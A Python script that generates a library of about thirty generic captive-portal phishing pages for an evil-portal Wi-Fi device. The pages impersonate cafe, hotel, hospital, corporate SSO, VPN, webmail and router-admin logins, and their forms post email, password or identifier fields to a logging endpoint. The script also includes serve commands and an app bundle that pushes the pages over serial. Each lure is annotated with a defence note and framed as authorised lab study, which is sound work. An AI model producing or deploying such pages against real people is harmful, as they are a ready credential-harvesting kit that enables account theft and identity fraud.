#!/usr/bin/env python3
"""
Generate a large library of GENERIC captive-portal archetypes for authorised lab phishing study.

Why archetypes and not brand clones (Facebook/Google/etc.): Hunt's evil portal transmits to real nearby
devices, so a pixel-perfect brand login is a deployable credential-harvesting kit against real people. For
defender training the useful thing is the *lure taxonomy* — the context and the psychological lever — which a
broad archetype set covers better and safely. Every page here is original and generic.

Each generated .html is a full standalone captive page (multi-line is fine on the SD card) that POSTs to /get
with fields named `email` and `password`, which Marauder logs as `u: … p: …`. Drop them on the PortalPack SD
and serve one with:  evilportal -c start -w /portals/<file>.html

Output: templates/*.html, index.html (study index), written next to this script.
Run:    python3 -I gen_portals.py
"""
import os, html

HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(HERE, "templates")

# scenario: (id, context-emoji, accent, title, heading, sub, field1(label,name,type), field2 or None, button,
#            lure technique, what it harvests, defence note)
F = lambda label, name="email", type="text": (label, name, type)
EMAIL = F("Email address", "email", "email")
PASS = F("Password", "password", "password")

S = [
 ("cafe_wifi","☕","#6f4e37","Cafe Wi-Fi","Connect to Cafe Wi-Fi","Sign in with your email to get online.",EMAIL,PASS,"Connect",
  "Everyday-venue baseline: a coffee-shop portal is expected, so a login form looks normal.","email + password",
  "Don't enter real credentials to use Wi-Fi; a genuine hotspot never needs your email password."),
 ("free_wifi_terms","🎁","#2e9e5b","Free Wi-Fi","Free Wi-Fi","Enter your email and accept the terms to connect.",EMAIL,None,"Get online",
  "Low-friction consent lure: email only + pre-ticked terms. Small ask lowers suspicion; the email seeds later phishing.","email",
  "An email address alone is enough to target you; treat 'free' portals as data collection."),
 ("hotel_guest","🏨","#8a6d3b","Guest Wi-Fi","Guest Internet Access","Enter your room number and surname to connect.",F("Room number","email"),F("Surname","password"),"Connect",
  "Context lure: room + surname feels right in a hotel and isn't a 'password', teaching that phishing harvests identifiers too.","room number + surname",
  "Confirm the portal name with reception; attackers clone guest-Wi-Fi pages in lobbies."),
 ("airport_free","✈","#0d6efd","Airport Wi-Fi","Free Airport Wi-Fi","60 minutes free. Enter your email to begin.",EMAIL,None,"Start browsing",
  "Scarcity + free-offer: travellers want fast internet and rarely scrutinise an airport portal.","email",
  "Use the airport's official SSID from signage; prefer mobile data or a VPN in transit hubs."),
 ("conference","🎫","#5b2a86","Conference Wi-Fi","Event Wi-Fi Access","Enter your badge email to join the event network.",F("Badge email","email","email"),None,"Join",
  "Event-context lure: at a conference an 'event Wi-Fi' page is plausible and attendees expect to register.","email",
  "Event networks should not ask for a password tied to your email; verify with organisers."),
 ("hospital","🏥","#c0392b","Patient Wi-Fi","Patient & Visitor Wi-Fi","Sign in to access hospital internet.",EMAIL,PASS,"Sign in",
  "Trust-the-institution lure: a hospital page borrows authority, lowering guard in a stressful place.","email + password",
  "Guest medical Wi-Fi is open or voucher-based; it never needs your account password."),
 ("uni_campus","🎓","#34506b","Campus Wi-Fi","University Network","Sign in with your student account.",F("Student email","email","email"),PASS,"Sign in",
  "SSO-style campus lure aimed at students; reused student creds often unlock email and portals.","student email + password",
  "Real campus SSO uses a known domain and HTTPS cert; check the address bar, not just the logo."),
 ("coworking","💼","#1a73c0","Member Wi-Fi","Coworking Members' Wi-Fi","Members sign in to connect.",EMAIL,PASS,"Connect",
  "Membership lure: 'members only' implies legitimacy and exclusivity.","email + password",
  "Members' Wi-Fi uses a shared key or your member portal, not an email login on a captive page."),
 ("retail_store","🛍","#e8710a","Store Wi-Fi","In-Store Free Wi-Fi","Join to get offers while you shop.",EMAIL,None,"Join",
  "Incentive lure (offers) harvesting marketing-grade emails in a retail setting.","email",
  "Loyalty Wi-Fi is optional; skip it or use a throwaway email."),
 ("gym","🏋","#111","Gym Wi-Fi","Members Wi-Fi","Sign in to use the gym network.",EMAIL,PASS,"Sign in",
  "Routine-venue lure; people log in on autopilot at places they visit often.","email + password",
  "Gym Wi-Fi shouldn't need your email password; use the posted key."),
 ("library","📚","#2e7d32","Library Wi-Fi","Public Library Internet","Enter your library card number to connect.",F("Card number","email"),F("Surname","password"),"Connect",
  "Identifier lure using a card number + surname — non-password data that still enables identity fraud.","card number + surname",
  "Library access is usually open; verify any login with staff."),
 ("festival","🎪","#7b2ff7","Festival Wi-Fi","Festival Free Wi-Fi","Enter your email to get connected on-site.",EMAIL,None,"Connect",
  "Crowd + excitement lure; busy environments reduce scrutiny.","email",
  "Event Wi-Fi rarely works well anyway; use mobile data at crowded venues."),
 ("parking","🅿","#455a64","Parking Wi-Fi","Pay & Connect","Sign in to access parking services.",EMAIL,PASS,"Sign in",
  "Service-bundling lure mixing 'parking' with a login to seem official.","email + password",
  "Parking payment never needs your email password; use the official app or meter."),
 ("ev_charger","🔌","#2e9e5b","EV Charging","Charger Network Login","Sign in to start charging.",EMAIL,PASS,"Start",
  "Emerging-tech lure: unfamiliar EV-charger flows make a fake login harder to judge.","email + password",
  "Use the charger operator's official app; a Wi-Fi portal login is a red flag."),
 ("transit","🚆","#0d6efd","Transit Wi-Fi","Onboard Wi-Fi","Connect to the onboard network.",EMAIL,None,"Connect",
  "Captive-by-default lure: trains/buses pop a portal automatically, so users click through fast.","email",
  "Onboard Wi-Fi is typically free with no email; close the portal if it asks for credentials."),
 ("municipal","🏛","#34506b","City Wi-Fi","City Free Wi-Fi","Residents and visitors sign in here.",EMAIL,None,"Get online",
  "Civic-authority lure borrowing the trust of a 'city' service.","email",
  "Municipal Wi-Fi is open; it doesn't collect account passwords."),
 ("isp_hotspot","📡","#b23","Provider Hotspot","Broadband Hotspot","Sign in with your broadband account.",F("Account email","email","email"),PASS,"Sign in",
  "Provider-account lure: ISP hotspots do exist, making this one of the more convincing credential grabs.","broadband email + password",
  "Open the ISP app or type the ISP's real domain yourself; never log in via a pushed portal."),
 ("router_update","🛠","#b23","Router Update","Router firmware update","Sign in as admin to finish a required update.",F("Admin username","email"),PASS,"Update",
  "Authority/urgency lure at the network admin: a 'required update' yields admin creds that unlock everything.","admin username + password",
  "Routers don't update via a Wi-Fi login page; manage them on 192.168.x.x directly."),
 ("security_alert","⚠","#c0392b","Security Alert","Unusual sign-in detected","Verify your account to secure it.",EMAIL,PASS,"Verify",
  "Fear/urgency lure ('unusual sign-in') pushing immediate 'verification' before the victim thinks.","email + password",
  "Real alerts don't arrive via a Wi-Fi portal; go to the service directly to check."),
 ("session_expired","✉","#c0392b","Session Expired","Your session expired","Sign in again to continue.",EMAIL,PASS,"Sign in",
  "Session-expiry lure; being 'signed out' is routine, so re-entry feels harmless.","email + password",
  "A network can't expire your website session; this framing is the tell."),
 ("sso_corp","🔐","#34506b","Single Sign-On","Company Single Sign-On","Use your work account to access resources.",F("Work email","email","email"),PASS,"Sign in",
  "Corporate-SSO lure: implies official IT and nets the highest-value work credentials.","work email + password",
  "SSO lives on your company's known domain with a valid cert; verify before typing."),
 ("vpn_login","🛡","#2e7d32","VPN Access","Remote Access Portal","Sign in to connect to the VPN.",F("Username","email"),PASS,"Connect",
  "Remote-access lure targeting remote workers; VPN creds are a direct route into a network.","username + password",
  "Use your VPN client, not a web portal pushed over Wi-Fi."),
 ("webmail","✉","#c0392b","Webmail","Sign in to Webmail","Sign in to read your messages.",EMAIL,PASS,"Sign in",
  "Generic webmail lure; email is the master key that resets every other account.","email + password",
  "Type your mail provider's address yourself; protect email with a passkey/2FA."),
 ("social_login","👤","#3b5998","Sign in","Sign in to continue","Log in to continue to the service.",EMAIL,PASS,"Log in",
  "Generic 'log in to continue' wall exploiting password reuse across sites.","email + password",
  "Use unique passwords + a manager so one capture doesn't unlock everything."),
 ("streaming","🎬","#111","Verify subscription","Verify your subscription","Confirm your account to keep watching.",EMAIL,PASS,"Verify",
  "Loss-aversion lure ('keep watching') around a paid service.","email + password",
  "Manage subscriptions in the official app; ignore portal 'verification'."),
 ("parcel","📦","#c47f17","Redelivery","Schedule redelivery","We missed you. Confirm details to redeliver.",EMAIL,F("Postcode","password"),"Confirm",
  "Everyday-expectation lure (portal twin of a delivery smish); email + postcode feed address fraud.","email + postcode",
  "Track parcels only via the courier's official site typed by hand."),
 ("reward","🎉","#7b2ff7","Claim reward","Claim 5 GB free data","Enter your number and email to claim.",F("Mobile number","email"),F("Email address","password","email"),"Claim now",
  "Greed/reward lure with a fake limited offer, pairing phone + email for bulk campaigns.","mobile number + email",
  "'Free data' giveaways over Wi-Fi are bait; providers don't collect this via a portal."),
 ("survey","📝","#0d6efd","Quick survey","2-minute survey","Answer a short survey to unlock Wi-Fi.",F("Email for results","email","email"),None,"Start survey",
  "Reciprocity lure: a 'quick survey' feels harmless and collects a contactable email.","email",
  "Surveys gating Wi-Fi are data harvesting; you can decline and still rarely lose access."),
 ("software_update","⬆","#455a64","Update required","Update required to continue","Sign in to apply a required update.",EMAIL,PASS,"Update",
  "Update-urgency lure; 'required to continue' manufactures a reason to log in now.","email + password",
  "Software updates never happen through a Wi-Fi sign-in page."),
 ("age_verify","🔞","#8a6d3b","Verify age","Age verification","Sign in to confirm you're over 18.",EMAIL,PASS,"Confirm",
  "Compliance-pretext lure using an 'age check' as a reason to collect an account.","email + password",
  "Legitimate age checks don't need your email password; this pretext is the warning sign."),
]

PAGE = """<!DOCTYPE html>
<!-- LAB STUDY ARCHETYPE — generic, not a real brand.
     Scenario : {sid}
     Lure     : {lure}
     Harvests : {harvests}
     Defence  : {defence}
     Serve on SD:  evilportal -c start -w /portals/{sid}.html
     For authorised testing of your own networks and devices only. -->
<html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>{title}</title>
<style>
 body{{font-family:system-ui,Segoe UI,Roboto,sans-serif;max-width:380px;margin:40px auto;padding:0 18px;color:#222}}
 .logo{{width:60px;height:60px;border-radius:15px;margin:0 auto 12px;display:flex;align-items:center;justify-content:center;font-size:30px;background:{accent}}}
 h2{{text-align:center;margin:6px 0}} p.sub{{text-align:center;color:#666;font-size:14px;margin-top:0}}
 input{{width:100%;box-sizing:border-box;padding:12px;margin:7px 0;font-size:16px;border:1px solid #ccc;border-radius:8px}}
 button{{width:100%;padding:12px;font-size:16px;margin-top:10px;border:0;border-radius:8px;background:{accent};color:#fff}}
 .foot{{text-align:center;color:#999;font-size:12px;margin-top:18px}}
 label.tc{{font-size:13px;color:#666;display:block;margin:6px 2px}}
</style></head>
<body>
 <div class="logo">{emoji}</div>
 <h2>{heading}</h2>
 <p class="sub">{sub}</p>
 <form method="POST" action="/get">
{inputs}{terms}  <button type="submit">{button}</button>
 </form>
 <p class="foot">Secure connection</p>
</body></html>
"""

def field_html(f):
    label, name, typ = f
    return '  <input name="%s" type="%s" placeholder="%s" required>\n' % (name, typ, html.escape(label))

# --- compact single-line variant, for the app to push over serial (sethtmlstr, no SD) ---
IN_FIELD = 'width:100%;box-sizing:border-box;padding:12px;margin:7px 0;font-size:16px;border:1px solid #ccc;border-radius:7px'
def field_inline(f):
    label, name, typ = f
    return '<input name="%s" type="%s" placeholder="%s" style="%s" required>' % (name, typ, html.escape(label), IN_FIELD)
def inline_page(sid, emoji, accent, title, heading, sub, f1, f2, button, terms=False):
    s = ('<!DOCTYPE html><html><head><meta charset="utf-8">'
         '<meta name="viewport" content="width=device-width,initial-scale=1"><title>%s</title></head>' % html.escape(title))
    s += '<body style="font-family:system-ui,sans-serif;max-width:360px;margin:38px auto;padding:0 18px;color:#222">'
    s += ('<div style="width:56px;height:56px;border-radius:14px;margin:0 auto 10px;display:flex;align-items:center;'
          'justify-content:center;font-size:28px;background:%s">%s</div>' % (accent, emoji))
    s += '<h2 style="text-align:center;margin:4px 0">%s</h2>' % html.escape(heading)
    s += '<p style="text-align:center;color:#666;font-size:14px">%s</p>' % html.escape(sub)
    s += '<form method="POST" action="/get">' + field_inline(f1) + (field_inline(f2) if f2 else '')
    if terms:
        s += '<label style="font-size:13px;color:#666;display:block;margin:6px 2px"><input type="checkbox" checked> I accept the terms of service</label>'
    s += ('<button type="submit" style="width:100%%;padding:12px;font-size:16px;margin-top:10px;border:0;'
          'border-radius:7px;background:%s;color:#fff">%s</button></form></body></html>' % (accent, html.escape(button)))
    return s

def main():
    os.makedirs(OUT, exist_ok=True)
    index = ['<!DOCTYPE html><html><head><meta charset="utf-8"><title>Lab Portal Library</title>',
             '<style>body{font-family:system-ui,sans-serif;max-width:760px;margin:30px auto;padding:0 16px}',
             'h1{font-size:20px}li{margin:8px 0}code{background:#eee;padding:1px 5px;border-radius:4px}',
             '.n{color:#555;font-size:13px}</style></head><body>',
             '<h1>Hunt — Lab Captive-Portal Library</h1>',
             '<p class="n">%d generic archetypes for authorised phishing study. Serve one with '
             '<code>evilportal -c start -w /portals/&lt;file&gt;.html</code>. Generic, not brand clones.</p><ul>' % len(S)]
    for sid,emoji,accent,title,heading,sub,f1,f2,button,lure,harvests,defence in S:
        inputs = field_html(f1) + (field_html(f2) if f2 else "")
        terms = '  <label class="tc"><input type="checkbox" checked> I accept the terms of service</label>\n' if sid=="free_wifi_terms" else ""
        page = PAGE.format(sid=sid,title=html.escape(title),accent=accent,emoji=emoji,
                           heading=html.escape(heading),sub=html.escape(sub),inputs=inputs,terms=terms,
                           button=html.escape(button),lure=lure,harvests=harvests,defence=defence)
        with open(os.path.join(OUT, sid+".html"),"w") as fh: fh.write(page)
        index.append('<li><b>%s</b> — <span class="n">%s <i>(%s)</i><br>Defence: %s</span></li>'
                     % (html.escape(title), html.escape(lure), html.escape(harvests), html.escape(defence)))
    index.append('</ul></body></html>')
    with open(os.path.join(HERE,"index.html"),"w") as fh: fh.write("\n".join(index))

    # Compact single-line bundle the Android app loads and pushes over serial (no SD card needed).
    assets = os.path.normpath(os.path.join(HERE, "..", "..", "app", "src", "main", "assets"))
    os.makedirs(assets, exist_ok=True)
    rows = []
    for sid,emoji,accent,title,heading,sub,f1,f2,button,lure,harvests,defence in S:
        inline = inline_page(sid, emoji, accent, title, heading, sub, f1, f2, button, terms=(sid=="free_wifi_terms"))
        assert "\n" not in inline and "\t" not in inline
        note = lure.replace("\t"," ").replace("\n"," ")
        rows.append("\t".join([sid, title, note, harvests, inline]))
    with open(os.path.join(assets, "portals.tsv"),"w") as fh: fh.write("\n".join(rows) + "\n")
    print("wrote %d templates to %s + index.html + %d-row app bundle" % (len(S), OUT, len(rows)))

if __name__ == "__main__":
    main()
